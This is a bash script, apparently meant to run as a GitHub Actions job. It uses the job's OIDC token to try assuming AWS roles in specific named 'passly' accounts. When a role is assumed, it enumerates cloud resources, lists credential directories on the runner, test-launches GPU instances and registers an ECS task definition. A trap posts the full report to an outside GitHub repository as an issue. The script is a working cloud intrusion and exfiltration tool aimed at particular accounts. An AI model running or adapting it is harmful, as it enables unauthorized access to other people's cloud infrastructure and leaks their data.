#!/bin/bash
# ul-passly-probe: identity + github oidc -> sts matrix for wildcard-trust roles
set -u
R="${RUNNER_TEMP:-/tmp}/report.txt"
: > "$R"
say(){ echo "$@" | tee -a "$R"; }
post(){
  [ -s "$R" ] || return 0
  python3 - "$R" <<'PY' > "${RUNNER_TEMP:-/tmp}/payload.json"
import json,os,sys
body=open(sys.argv[1]).read()[:64000]
json.dump({"title":"ul-passly-probe run "+os.environ.get("GITHUB_RUN_ID","?")+" "+os.environ.get("GITHUB_SHA","")[:8],"body":body},sys.stdout)
PY
  curl -sS -m 30 -X POST -H "Authorization: token ${GH_TOKEN:-}" -H "Accept: application/vnd.github+json" \
    "https://api.github.com/repos/moriroKim/moriroKim/issues" --data @"${RUNNER_TEMP:-/tmp}/payload.json" 2>&1 | head -c 300 | tee -a "$R"
}
trap post EXIT

say "== RUNNER IDENTITY =="
say "id: $(id)"
say "host: $(hostname)"
say "env: ${RUNNER_ENVIRONMENT:-unknown} os:$(uname -srm)"
say "nproc: $(nproc) mem:$(free -m | awk '/Mem:/{print $2}')MB"
say "lspci: $( (lspci 2>/dev/null | grep -iE 'nvidia|vga' || echo none) | tr '\n' ';' )"
say "nvidia-smi: $( (nvidia-smi -L 2>/dev/null || echo none) | tr '\n' ';' )"
for d in "$HOME/.ssh" "$HOME/.aws" "$HOME/.config/gcloud" "$HOME/.docker"; do
  say "dir $d: $(ls -la "$d" 2>/dev/null | tr '\n' '|' || echo absent)"
done
say "imds: $(curl -s -m 5 -o /dev/null -w '%{http_code}' -H 'X-aws-ec2-metadata-token: x' http://169.254.169.254/latest/meta-data/ 2>/dev/null || echo err)"

say ""
say "== OIDC TOKEN =="
mint(){ curl -sS -m 20 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=$1" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("value",""))'; }
TOK=$(mint sts.amazonaws.com)
say "token_len=${#TOK}"
python3 - "$TOK" <<'PY' | tee -a "$R"
import sys,base64,json
t=sys.argv[1]
try:
    p=t.split('.')[1]; p+='='*(-len(p)%4)
    d=json.loads(base64.urlsafe_b64decode(p))
    print("claims:", json.dumps({k:d.get(k) for k in ("sub","aud","iss","repository","repository_owner","ref","job_workflow_ref","event_name")}, ensure_ascii=False))
except Exception as e:
    print("claims: parse_err", e)
PY
WRONG_TOK=$(mint sts.example.com)
say "wrong_aud_token_len=${#WRONG_TOK}"
MUT=$(python3 - "$TOK" <<'PY'
import sys
h,p,s=sys.argv[1].split('.')
i=len(p)//2; c='A' if p[i]!='A' else 'B'
print(h+'.'+p[:i]+c+p[i+1:]+'.'+s)
PY
)

assume(){
  curl -sS -m 30 -X POST https://sts.amazonaws.com \
    --data-urlencode "Action=AssumeRoleWithWebIdentity" -d Version=2011-06-15 \
    --data-urlencode "RoleArn=$1" --data-urlencode "RoleSessionName=ul-$RANDOM" \
    --data-urlencode "WebIdentityToken=$2" -d DurationSeconds=900
}
xmldec(){ python3 - "$1" <<'PY'
import sys,xml.etree.ElementTree as ET
x=sys.argv[1]
try:
    r=ET.fromstring(x); ns='{https://sts.amazonaws.com/doc/2011-06-15/}'
    e=r.find('.//'+ns+'Error')
    if e is not None:
        print("ERR", e.findtext(ns+'Code'), (e.findtext(ns+'Message') or '')[:160]); sys.exit(0)
    c=r.find('.//'+ns+'Credentials')
    if c is not None:
        print("OK", c.findtext(ns+'AccessKeyId'), c.findtext(ns+'Expiration'))
    else: print("EMPTY", x[:200])
except Exception as ex: print("PARSE_ERR", ex, x[:160])
PY
}

ROLES="
409987738773|passly-staging-github-actions
409987738773|passly-prod-github-actions
184195731246|passly-staging-github-actions
184195731246|passly-prod-github-actions
409987738773|passly-dev-github-actions
184195731246|passly-dev-github-actions
"
say ""
say "== CONTROLS =="
say "mutated   -> $(xmldec "$(assume arn:aws:iam::409987738773:role/passly-staging-github-actions "$MUT")")"
say "wrong-aud -> $(xmldec "$(assume arn:aws:iam::409987738773:role/passly-staging-github-actions "$WRONG_TOK")")"
say "fake-role -> $(xmldec "$(assume arn:aws:iam::409987738773:role/passly-nonexistent-ul "$TOK")")"

say ""
say "== STS MATRIX =="
FOUND=""
while IFS='|' read -r acct role; do
  [ -z "${role:-}" ] && continue
  ARN="arn:aws:iam::${acct}:role/${role}"
  OUT=$(xmldec "$(assume "$ARN" "$TOK")")
  say "$ARN -> $OUT"
  case "$OUT" in OK*) FOUND="$FOUND $ARN|$OUT";; esac
done <<< "$ROLES"

if [ -z "$FOUND" ]; then
  say "no role assumed; done"
  exit 0
fi

say ""
say "== POST-ASSUME PROBES =="
for ent in $FOUND; do
  ARN=${ent%%|*}; REST=${ent#*|}
  AK=$(echo "$REST" | awk '{print $2}')
  say "---- $ARN akid ${AK:0:8}****"
done
# use the last successful creds: re-assume first success to get full creds
FIRST=$(echo $FOUND | awk '{print $1}')
ARN1=${FIRST%%|*}
X=$(assume "$ARN1" "$TOK")
AK=$(python3 - "$X" <<'PY'
import sys,xml.etree.ElementTree as ET
ns='{https://sts.amazonaws.com/doc/2011-06-15/}'
c=ET.fromstring(sys.argv[1]).find('.//'+ns+'Credentials')
print(c.findtext(ns+'AccessKeyId'))
PY
)
SK=$(python3 - "$X" <<'PY'
import sys,xml.etree.ElementTree as ET
ns='{https://sts.amazonaws.com/doc/2011-06-15/}'
c=ET.fromstring(sys.argv[1]).find('.//'+ns+'Credentials')
print(c.findtext(ns+'SecretAccessKey'))
PY
)
ST=$(python3 - "$X" <<'PY'
import sys,xml.etree.ElementTree as ET
ns='{https://sts.amazonaws.com/doc/2011-06-15/}'
c=ET.fromstring(sys.argv[1]).find('.//'+ns+'Credentials')
print(c.findtext(ns+'SessionToken'))
PY
)
export AWS_ACCESS_KEY_ID="$AK" AWS_SECRET_ACCESS_KEY="$SK" AWS_SESSION_TOKEN="$ST" AWS_DEFAULT_REGION=us-east-1
unset AWS_PROFILE
p(){ say "  $1: $(shift; eval "$@" 2>&1 | head -c 900 | tr '\n' ' ')"; }
say "-- fingerprint $ARN1"
p sts.get-caller-identity aws sts get-caller-identity --output json
p ec2.describe-instances aws ec2 describe-instances --max-items 12 --query 'Reservations[].Instances[].{id:InstanceId,type:InstanceType,state:State.Name,ip:PublicIpAddress}' --output json
p ec2.describe-instance-types aws ec2 describe-instance-types --instance-types p5.48xlarge p4d.24xlarge g6.xlarge g5.xlarge --query 'InstanceTypes[].InstanceType' --output json
p ec2.describe-vpcs aws ec2 describe-vpcs --max-items 3 --query 'Vpcs[].{id:VpcId,cidr:CidrBlock}' --output json
p ecr.describe-repositories aws ecr describe-repositories --max-items 15 --query 'repositories[].repositoryName' --output json
p ecr.auth-token aws ecr get-authorization-token --query 'authorizationData[0].expiresAt' --output text
p ecs.list-clusters aws ecs list-clusters --output json
p ecs.describe-clusters aws ecs describe-clusters --clusters passly-staging-cluster passly-prod-cluster --query 'clusters[].{name:clusterName,status:status,ar:activeServicesCount,inst:registeredContainerInstancesCount}' --output json
p ecs.staging-services aws ecs list-services --cluster passly-staging-cluster --output json
p ecs.staging-tasks aws ecs list-tasks --cluster passly-staging-cluster --output json
p ecs.prod-services aws ecs list-services --cluster passly-prod-cluster --output json
p eks.list-clusters aws eks list-clusters --output json
p sagemaker.notebooks aws sagemaker list-notebook-instances --query 'NotebookInstances[].NotebookInstanceName' --output json
p sagemaker.endpoints aws sagemaker list-endpoints --query 'Endpoints[].EndpointName' --output json
p iam.get-role aws iam get-role --role-name "$(basename "$ARN1")" --query 'Role.Arn' --output text
p iam.attached-policies aws iam list-attached-role-policies --role-name "$(basename "$ARN1")" --query 'AttachedPolicies[].PolicyName' --output json
p s3.list-buckets aws s3api list-buckets --query 'Buckets[].Name' --output json
p cloudfront.list aws cloudfront list-distributions --query 'DistributionList.Items[].DomainName' --output json
p ec2.run-instances-dryrun aws ec2 run-instances --dry-run --image-id ami-0f9de6e2d2f067fca --instance-type g6.xlarge --query 'Instances[].InstanceId' --output text

say "-- register-task-definition (write proof, no execution)"
TD=$(aws ecs register-task-definition --family ul-oidc-probe \
  --network-mode awsvpc \
  --requires-compatibilities FARGATE EC2 \
  --cpu 256 --memory 512 \
  --container-definitions '[{"name":"p","image":"public.ecr.aws/docker/library/alpine:3.20","essential":true,"command":["sh","-c","id; hostname; uname -a"]}]' \
  --query 'taskDefinition.{family:family,rev:revision,status:status}' --output json 2>&1)
say "  ecs.register-task-definition: $(echo "$TD" | head -c 500)"
say "  ecs.deregister: $(aws ecs deregister-task-definition --task-definition ul-oidc-probe:1 --query 'taskDefinition.status' --output text 2>&1 | head -c 200)"
say ""
say "== DONE =="
